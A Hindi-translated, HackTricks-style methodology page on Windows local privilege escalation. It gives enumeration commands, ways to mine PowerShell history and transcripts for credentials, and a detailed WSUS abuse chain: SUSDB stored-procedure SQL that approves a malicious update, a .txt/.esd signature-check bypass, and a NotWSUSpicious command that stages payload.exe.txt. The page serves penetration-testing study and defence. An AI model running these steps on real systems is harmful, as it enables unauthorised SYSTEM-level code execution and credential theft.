# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>विंडोज़ स्थानीय विशेषाधिकार वृद्धि

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**विंडोज़ पर स्थानीय विशेषाधिकार-वृद्धि के संभावित रास्ते खोजने का सबसे अच्छा टूल:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

यह पृष्ठ कई आधारभूत मार्गदर्शिकाओं से सामान्य विंडोज़ विशेषाधिकार-वृद्धि पद्धति को एकत्रित करता है।<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> इसकी व्यावहारिक गणना प्रक्रिया में समुदाय की कार्यशालाओं और जाँच-सूचियों से मिली जानकारी भी शामिल है।<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> ऐतिहासिक हमले की सामग्री में विंडोज़ विशेषाधिकार वृद्धि पर DerbyCon प्रस्तुति भी शामिल है।<sup>[[5]](#references)</sup>

संक्षिप्त समीक्षा के लिए, [स्थानीय विशेषाधिकार वृद्धि जाँच-सूची](../checklist-windows-privilege-escalation.md) का उपयोग करें।

## <span class="translation-source-anchor" id="initial-windows-theory"></span>विंडोज़ का प्रारंभिक सिद्धांत

### <span class="translation-source-anchor" id="access-tokens"></span>एक्सेस टोकन

**यदि आप नहीं जानते कि विंडोज़ एक्सेस टोकन क्या होते हैं, तो आगे बढ़ने से पहले यह पृष्ठ पढ़ें:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL—DACL/SACL/ACE

**ACL—DACL/SACL/ACE के बारे में अधिक जानकारी के लिए निम्नलिखित पृष्ठ देखें:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>अखंडता स्तर

**यदि आप नहीं जानते कि विंडोज़ में अखंडता स्तर क्या होते हैं, तो आगे बढ़ने से पहले यह पृष्ठ पढ़ें:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windows सुरक्षा नियंत्रण

विंडोज़ में ऐसी कई चीज़ें हैं जो **आपको सिस्टम की गणना करने से रोक** सकती हैं, निष्पादन योग्य फ़ाइलें चलाने से रोक सकती हैं, या यहाँ तक कि **आपकी गतिविधियों का पता लगा** सकती हैं। विशेषाधिकार-वृद्धि की गणना शुरू करने से पहले, आपको निम्नलिखित **पृष्ठ** **पढ़ना** चाहिए और इन सभी **रक्षा** **तंत्रों** की **गणना** करनी चाहिए:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

भौतिक पहुँच से ऑफ़लाइन UEFI NVRAM संपादन को प्री-बूट DMA और विंडोज़ `SYSTEM` मेमोरी पैचिंग की प्रक्रिया में भी बदला जा सकता है:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Admin Protection / UIAccess द्वारा बिना सूचना विशेषाधिकार वृद्धि

`RAiLaunchAdminProcess` के ज़रिए शुरू की गई UIAccess प्रक्रियाओं का दुरुपयोग करके, AppInfo के सुरक्षित-पथ जाँचों को बाइपास करने पर, बिना किसी प्रॉम्प्ट के High IL तक पहुँचा जा सकता है। UIAccess/Admin Protection बाइपास की विशेष कार्यप्रणाली यहाँ देखें:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Secure Desktop की पहुँच-योग्यता रजिस्ट्री प्रसार सुविधा का दुरुपयोग करके मनमाने SYSTEM रजिस्ट्री लेखन (RegPwn) किए जा सकते हैं:<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

हाल के विंडोज़ बिल्ड में **SMB मनमाना-पोर्ट** LPE का रास्ता भी जोड़ा गया है, जिसमें विशेषाधिकार प्राप्त स्थानीय NTLM प्रमाणीकरण को पुनः उपयोग किए गए SMB TCP कनेक्शन के ज़रिए वापस परावर्तित किया जाता है:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>सिस्टम जानकारी

मौजूदा PowerShell सत्र से स्थानीय इन्वेंटरी के लिए, [.NET के साथ विंडोज़ की गणना](../basic-powershell-for-pentesters/dotnet-enumeration.md) देखें। ये उदाहरण अलग गणना निष्पादन योग्य फ़ाइलें चलाए बिना नीचे दी गई जाँचों के पूरक हैं।

### <span class="translation-source-anchor" id="version-info-enumeration"></span>संस्करण जानकारी की गणना

जाँचें कि क्या विंडोज़ के इस संस्करण में कोई ज्ञात भेद्यता है (लागू किए गए पैच भी जाँचें)।

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>संस्करण के शोषण

यह [साइट](https://msrc.microsoft.com/update-guide/vulnerability) Microsoft सुरक्षा कमज़ोरियों के बारे में विस्तृत जानकारी खोजने के लिए उपयोगी है। इस डेटाबेस में 4,700 से अधिक सुरक्षा कमज़ोरियाँ हैं, जो Windows परिवेश के **विशाल आक्रमण क्षेत्र** को दर्शाती हैं।

**सिस्टम पर**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_वॉटसन_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas में watson शामिल है)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — OS बिल्ड, इंस्टॉल किए गए अपडेट और संभावित सलाहकार सूचनाओं की सूची बनाता है; किसी परिणाम को लागू मानने से पहले सटीक उत्पाद और उसके बाद जारी अपडेट की पुष्टि करें।

किसी संस्करण-विशिष्ट स्थानीय एक्सप्लॉइट के लिए, OS आर्किटेक्चर के साथ-साथ **चल रही प्रक्रिया के आर्किटेक्चर** की भी जाँच करें। 64-बिट Windows पर, 32-बिट प्रक्रिया [WOW64 फ़ाइल-सिस्टम रीडायरेक्शन](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector) के अधीन होती है: `%windir%\System32` आम तौर पर 32-बिट सिस्टम डायरेक्टरी पर जाता है, जबकि `%windir%\Sysnative` उस प्रक्रिया को नेटिव सिस्टम डायरेक्टरी तक पहुँच देता है। यह उपनाम 64-बिट प्रक्रिया के लिए उपलब्ध नहीं होता। OS बिल्ड या अनुपस्थित KB का संभावित संकेत एक्सप्लॉइट की संभावना साबित नहीं करता; चल रहे बिल्ड, इंस्टॉल किए गए या बाद में जारी अपडेट, प्रक्रिया आर्किटेक्चर, और एक्सप्लॉइट की पूर्वापेक्षाओं की तुलना संबंधित समस्या के लिए [Microsoft सुरक्षा बुलेटिन](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) से करें।

सेवा की मेमोरी करप्शन के उदाहरण के लिए, [क्लाइंट-नियंत्रित MIDI साझा-मेमोरी रिंग ऑफ़सेट](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions) देखें। प्रकाशित स्टैक ऑफ़सेट केवल परीक्षण किए गए बिल्ड पर लागू होते हैं; `LOCAL SERVICE` तक पहुँचना बाद के [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) चरण से अलग है, जो `SYSTEM` तक पहुँचाता है।<sup>[[44]](#references)</sup>

**सिस्टम जानकारी के साथ स्थानीय रूप से**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**एक्सप्लॉइट्स के GitHub रिपॉज़िटरी:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>वातावरण

क्या पर्यावरण चर में कोई क्रेडेंशियल/Juicy जानकारी सहेजी गई है?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShell इतिहास

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

लिखने योग्य [PowerShell प्रोफ़ाइल](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) स्टार्टअप पर निष्पादन का एक अलग सुराग है; इसे विशेषाधिकार-उन्नयन मानने से पहले जाँचें कि क्या अधिक विशेषाधिकार वाला उपयोगकर्ता वास्तव में उस प्रोफ़ाइल को लोड करता है।

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShell ट्रांसक्रिप्ट फ़ाइलें

इसे चालू करने का तरीका आप [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/) में जान सकते हैं

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` केवल एक उदाहरण है। [PowerShell ट्रांसक्रिप्शन नीति](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) आम तौर पर प्रत्येक उपयोगकर्ता के Documents फ़ोल्डर में लिखती है, लेकिन `OutputDirectory` सेटिंग या `Start-Transcript -OutputDirectory` फ़ाइलों को किसी साझा या छिपे हुए फ़ोल्डर में भेज सकती है। ट्रांसक्रिप्ट देखने से पहले प्रभावी आउटपुट पथ और फ़ाइल ACL जाँचें: इसमें कमांड आर्ग्युमेंट और आउटपुट हो सकते हैं, जिनमें क्रेडेंशियल भी शामिल हैं। पढ़ने योग्य ट्रांसक्रिप्ट तभी एक सुराग है, जब उसकी सामग्री उपयोगी उच्च-अधिकार वाली पहचान उजागर करे और उस पहचान से संबंधित संदर्भ में लॉग इन किया जा सके।

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell मॉड्यूल लॉगिंग

PowerShell पाइपलाइन के निष्पादन का विवरण दर्ज किया जाता है, जिसमें चलाए गए कमांड, कमांड इनवोकेशन और स्क्रिप्ट के हिस्से शामिल हैं। हालाँकि, निष्पादन का पूरा विवरण और आउटपुट परिणाम दर्ज न भी हों।

इसे सक्षम करने के लिए, दस्तावेज़ के "ट्रांसक्रिप्ट फ़ाइलें" अनुभाग में दिए गए निर्देशों का पालन करें और **"Powershell Transcription"** के बजाय **"Module Logging"** चुनें।

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

PowerShell लॉग से पिछली 15 घटनाएँ देखने के लिए, आप यह चला सकते हैं:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **स्क्रिप्ट ब्लॉक लॉगिंग**

स्क्रिप्ट के निष्पादन की पूरी गतिविधि और संपूर्ण सामग्री का रिकॉर्ड दर्ज किया जाता है, जिससे चलते समय कोड के हर ब्लॉक का दस्तावेज़ीकरण सुनिश्चित होता है। यह प्रक्रिया हर गतिविधि का व्यापक ऑडिट ट्रेल सुरक्षित रखती है, जो फॉरेंसिक जाँच और दुर्भावनापूर्ण व्यवहार के विश्लेषण के लिए उपयोगी है। निष्पादन के समय सभी गतिविधियों का दस्तावेज़ीकरण करके, प्रक्रिया की विस्तृत जानकारी उपलब्ध कराई जाती है।

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

स्क्रिप्ट ब्लॉक की लॉगिंग घटनाएँ Windows Event Viewer में इस पथ पर मिल सकती हैं: **Application and Services Logs > Microsoft > Windows > PowerShell > Operational**।\
पिछली 20 घटनाएँ देखने के लिए, आप यह चला सकते हैं:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>इंटरनेट सेटिंग्स

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>ड्राइव

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

पहले दिए गए मार्गदर्शन में जोखिम का सार इस प्रकार बताया गया था:

यदि अपडेट http से अनुरोध किए जाते हैं, http**S** से नहीं, तो आप सिस्टम को जोखिम में डाल सकते हैं।

HTTP WSUS एंडपॉइंट, अपडेट मेटाडेटा के अवरोधन की जाँच के लिए एक सुराग है। शोषण इस बात पर भी निर्भर करता है कि क्लाइंट उस WSUS सर्वर का उपयोग करता है या नहीं, हमलावर उसके ट्रैफ़िक को रोक या नियंत्रित सकता है या नहीं, और क्लाइंट की अपडेट-विश्वास तथा इंस्टॉलेशन नीति क्या है। केवल URL से कोड निष्पादन सिद्ध नहीं होता। [Microsoft WSUS मेटाडेटा के लिए TLS की सिफ़ारिश करता है](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus)।

सबसे पहले, cmd में यह चलाकर जाँचें कि नेटवर्क गैर-SSL WSUS अपडेट का उपयोग करता है या नहीं:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

या PowerShell में यह चलाएँ:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

यदि आपको इनमें से कोई जवाब मिलता है:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

और यदि `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` या `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` का मान `1` के बराबर है।

मूल प्रयोज्यता कथन यह था:

तो, **इसका शोषण किया जा सकता है।** यदि अंतिम रजिस्ट्री का मान 0 के बराबर है, तो WSUS प्रविष्टि को अनदेखा किया जाएगा।

जब `UseWUServer` का मान `1` होता है, तो Windows Update कॉन्फ़िगर की गई इंट्रानेट सेवा का उपयोग करता है। यह HTTP इंटरसेप्शन पथ की एक पूर्वापेक्षा की पुष्टि करता है, लेकिन यह साबित नहीं करता कि इंटरसेप्शन, दुर्भावनापूर्ण अपडेट की स्वीकृति या उन्नत विशेषाधिकारों के साथ इंस्टॉलेशन संभव है। जब इसका मान `0` होता है, तो उस नीति के तहत यह विशेष कॉन्फ़िगर किया गया WSUS एंडपॉइंट नहीं चुना जाता।

इन कमजोरियों का फायदा उठाने के लिए आप ऐसे टूल इस्तेमाल कर सकते हैं: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- ये MiTM के लिए हथियारबंद किए गए एक्सप्लॉइट स्क्रिप्ट हैं, जो गैर-SSL WSUS ट्रैफ़िक में 'नकली' अपडेट डालती हैं।

यहाँ शोध पढ़ें:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**पूरी रिपोर्ट यहाँ पढ़ें**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
मूलतः, यह वह खामी है जिसका फ़ायदा यह बग उठाता है:

> यदि हमारे पास अपने स्थानीय उपयोगकर्ता के प्रॉक्सी को संशोधित करने की क्षमता है, और Windows Updates Internet Explorer की सेटिंग में कॉन्फ़िगर किए गए प्रॉक्सी का उपयोग करता है, तो हमारे पास अपने एसेट पर अपने ट्रैफ़िक को इंटरसेप्ट करने और उन्नत विशेषाधिकार वाले उपयोगकर्ता के रूप में कोड चलाने के लिए स्थानीय रूप से [PyWSUS](https://github.com/GoSecure/pywsus) चलाने की क्षमता भी है।
>
> इसके अलावा, चूँकि WSUS सेवा मौजूदा उपयोगकर्ता की सेटिंग का उपयोग करती है, इसलिए यह उसके प्रमाणपत्र स्टोर का भी उपयोग करेगी। यदि हम WSUS होस्टनाम के लिए एक सेल्फ़-साइंड प्रमाणपत्र बनाकर उसे मौजूदा उपयोगकर्ता के प्रमाणपत्र स्टोर में जोड़ दें, तो हम HTTP और HTTPS, दोनों प्रकार के WSUS ट्रैफ़िक को इंटरसेप्ट कर पाएँगे। WSUS प्रमाणपत्र पर ट्रस्ट-ऑन-फ़र्स्ट-यूज़ प्रकार का सत्यापन लागू करने के लिए HSTS-जैसी कोई व्यवस्था इस्तेमाल नहीं करता। यदि प्रस्तुत प्रमाणपत्र उपयोगकर्ता द्वारा विश्वसनीय है और उसमें सही होस्टनाम है, तो सेवा उसे स्वीकार कर लेगी।

आप इस भेद्यता का फायदा [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) टूल से उठा सकते हैं (इसके उपलब्ध होने के बाद)।

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>WSUS व्यवस्थापक-नियंत्रित अपडेट

एक अलग रास्ता तब संभव है, जब मौजूदा पहचान के पास WSUS सर्वर पर अपडेट **प्रकाशित और स्वीकृत करने** की अनुमति हो। सर्वर के `WSUS Administrators` समूह की प्रभावी सदस्यता और सौंपी गई किसी भी WSUS अनुमति की जाँच करें, फिर उस क्लाइंट कंप्यूटर समूह की पहचान करें जिसे स्वीकृत अपडेट मिलेगा। [Microsoft को अपडेट स्वीकृत करने के लिए WSUS Administrator विशेषाधिकारों की आवश्यकता होती है](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), और [प्रकाशन के लिए ट्रस्ट संबंध का दस्तावेज़ देता है](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): क्लाइंट को स्थानीय रूप से प्रकाशित सामग्री के लिए इस्तेमाल किए गए हस्ताक्षर प्रमाणपत्र पर भरोसा होना चाहिए। इसे विशेषाधिकार-वृद्धि का रास्ता मानने से पहले पुष्टि करें कि संभावित अपडेट पर हस्ताक्षर किए गए हैं और उसे स्वीकार किया गया है, वह लक्ष्य पर लागू होता है, और अधिक विशेषाधिकार वाले संदर्भ में इंस्टॉल होता है। केवल HTTP `WUServer` मान या समूह का नाम इन शर्तों को साबित नहीं करता।

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>SUSDB कस्टम-अपडेट का दुरुपयोग: `.txt`/`.esd` के ज़रिए अहस्ताक्षरित पेलोड

यह HTTP WSUS कनेक्शन को इंटरसेप्ट करने से अलग ट्रस्ट-बाउंड्री विफलता है: इसकी पूर्वापेक्षा कस्टम अपडेट प्रकाशित और स्वीकृत करने के लिए **WSUS डेटाबेस (`SUSDB`) की संग्रहीत प्रक्रियाओं** तक पर्याप्त पहुँच है। एक व्यावहारिक शुरुआती रास्ता अपस्ट्रीम WSUS कंप्यूटर खाते को `SUSDB` होस्ट करने वाले किसी अलग MSSQL सर्वर तक रिले करना है; सटीक पूर्वापेक्षा डिप्लॉयमेंट पर निर्भर करती है, इसलिए SQL व्यवस्थापक अधिकार मान लेने के बजाय पहले `EXECUTE` अनुमतियों की गणना करें।<sup>[[38]](#references)[[39]](#references)</sup>

HTTP/8530 से LDAP, SMB या AD CS तक WSUS क्लाइंट प्रमाणीकरण को रिले करने वाले अलग हमले के रास्ते के लिए, [NTLM रिले के लिए WSUS HTTP का दुरुपयोग](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8) देखें।

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>बाहरी डेटाबेस रिले और प्रक्रिया अनुमतियों की पुष्टि करें

जिन डिप्लॉयमेंट में WSUS बाहरी SQL Server का उपयोग करता है, वहाँ पहले जाँचें कि WSUS सर्वर खाता डेटाबेस से प्रमाणित हो सकता है या नहीं और NTLM रिले उस लिस्नर तक पहुँचता है या नहीं। सर्वर की SQL भूमिका अपडेट प्रकाशित करने की प्रक्रियाएँ उपलब्ध करा सकती है, भले ही सीधे तालिका में लिखने की अनुमति न हो; `UPDATE` का `SUSDB` पर विफल होना यह साबित नहीं करता कि प्रकाशन अवरुद्ध है। कस्टम अपडेट का प्रयास करने से पहले किसी अधिकृत SQL सत्र में प्रभावी पहचान, भूमिका सदस्यता और प्रक्रिया अनुमतियों की जाँच करें।<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

वैध अपडेट मेटाडेटा को फिर से तैयार करने में लाइव प्रक्रिया परिभाषाएँ और इंस्टॉल किया गया `SoftwareDistributionPackage.xsd` उपयोगी हैं। बंडल पैरेंट और पेलोड चाइल्ड, दोनों को `UpdateIdentity` (फ़्रैगमेंट प्रकार `1`), `LocalizedProperties` (`4`) और `ExtendedProperties` (`2`) की आवश्यकता होती है; प्रत्येक `spImportUpdate` कॉल से मिला स्थानीय संशोधन ID दर्ज करें और बंडल संबंध, डाइजेस्ट, आकार, सामग्री URL और संशोधन को सुसंगत रखें। यह एक स्थिति-संरक्षित प्रकाशन कार्यप्रवाह है, इसलिए संग्रहित प्रक्रिया की एक सफल कॉल क्लाइंट-साइड निष्पादन का प्रमाण नहीं है।<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>अपडेट बनाएँ, लक्षित करें और अनुमोदित करें

कस्टम-अपडेट कार्यप्रवाह, सीमित प्रकाशन API के रूप में वैध WSUS प्रक्रियाओं का उपयोग करता है। स्थिति में होने वाले मुख्य बदलाव ये हैं:<sup>[[38]](#references)</sup>

| चरण | संबंधित संग्रहित प्रक्रियाएँ |
| --- | --- |
| अपडेट मेटाडेटा आयात करें | `spImportUpdate` |
| पूर्वापेक्षित, स्थानीयकृत और विस्तारित XML फ़्रैगमेंट संग्रहीत करें | `spSaveXMLFragment` |
| सामग्री डाइजेस्ट को हमलावर-नियंत्रित URL से जोड़ें | `spSetBatchURL` |
| कंप्यूटर समूह की सूची बनाएँ/बनाएँ और क्लाइंट जोड़ें | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| उस समूह के लिए इंस्टॉलेशन अनुमोदित करें | `spDeployUpdate` के साथ `@actionID = 0` और `@isAssigned = 1` |

फ़ाइल का नाम, डाइजेस्ट, आकार और `CommandLineInstallation` हैंडलर, आयात किए गए मेटाडेटा/फ़्रैगमेंट में एक-दूसरे से मेल खाने चाहिए। सामग्री URL और लक्ष्य समूह निर्धारित करने के बाद, अंतिम अनुमोदन कुछ इस तरह होता है; उदाहरण GUID दोहराने के बजाय नए अपडेट, समूह और डिप्लॉयमेंट पहचानकर्ताओं का उपयोग करें।<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>एक्सटेंशन-आधारित हस्ताक्षर बायपास

WSUS आमतौर पर मनमानी अहस्ताक्षरित निष्पादन योग्य सामग्री को अस्वीकार कर देता है। हालाँकि, `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` .NET `VerifyFile` पथ, दिए गए फ़ाइलनाम के `.txt` या `.esd` पर समाप्त होने पर, उसके प्रमाणपत्र-जाँच फ़्लैग को false पर सेट कर देता है; इसके बाद, पहले यह साबित किए बिना कि बाइट्स टेक्स्ट हैं या वैध ESD इमेज, `CheckCertificateSignature` को छोड़ दिया जाता है। इसलिए, उदाहरण के लिए, `payload.exe.txt` नाम वाली अपरिवर्तित PE फ़ाइल सामग्री सत्यापन में सफल हो सकती है और बाद में अपडेट के कमांड-लाइन इंस्टॉलेशन हैंडलर द्वारा लॉन्च की जा सकती है। यह नीति/प्रकार-भ्रम संबंधी बग है, हस्ताक्षर की जालसाज़ी नहीं।<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS-संगत स्टेजिंग और स्वचालन

`spDeployUpdate` को कॉल करने से WSUS पंजीकृत सामग्री फ़ेच करता है। स्रोत को BITS की HTTP अपेक्षाएँ पूरी करनी होंगी: केवल पहुँच योग्य URL होना पर्याप्त नहीं, क्योंकि ट्रांसफ़र में शुरुआती `HEAD`/`GET` प्रवाह और बाइट-रेंज अनुरोध शामिल होते हैं। Range समर्थन के बिना सर्वर, WSUS सिंक्रनाइज़ेशन में `EventId=364` उत्पन्न करता है, जिसमें बताया जाता है कि BITS को Range प्रोटोकॉल हेडर की आवश्यकता है।<sup>[[39]](#references)</sup>

शोध PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) आयात/फ़्रैगमेंट/URL/समूह/डिप्लॉयमेंट शृंखला के लिए आवश्यक SQL तैयार करता है, इसे निष्पादित करने हेतु संशोधित MSSQL क्लाइंट शामिल करता है, और सामग्री स्टेजिंग के लिए `BitsWebServer.py` उपलब्ध कराता है। न्यूनतम अधिकृत-लैब कमांड है:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>बिना निगरानी निष्पादन और पुनःप्रयास के बाद भी बने रहने की क्षमता

क्लाइंट-साइड सहभागिता नीति पर निर्भर करती है। `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, विकल्प `4 - Auto download and schedule install`, से स्वीकृत अपडेट, उपयोगकर्ता द्वारा उसे मैन्युअल रूप से चुने बिना, कॉन्फ़िगर किए गए शेड्यूल के अनुसार डाउनलोड और इंस्टॉल होता है। परीक्षण में, जिस पेलोड का अपडेट विफल/अपूर्ण रहा, वह कॉलबैक प्रक्रिया के बाहर निकलने के तुरंत बाद फिर से प्रस्तुत किया गया; इसलिए पुनःप्रयास का व्यवहार बार-बार होने वाली निष्पादन-स्थायित्व क्षमता बन सकता है; यह शोर पैदा करता है, क्योंकि क्लाइंट अपडेट-विफल स्थिति दिखाता है।<sup>[[39]](#references)</sup>

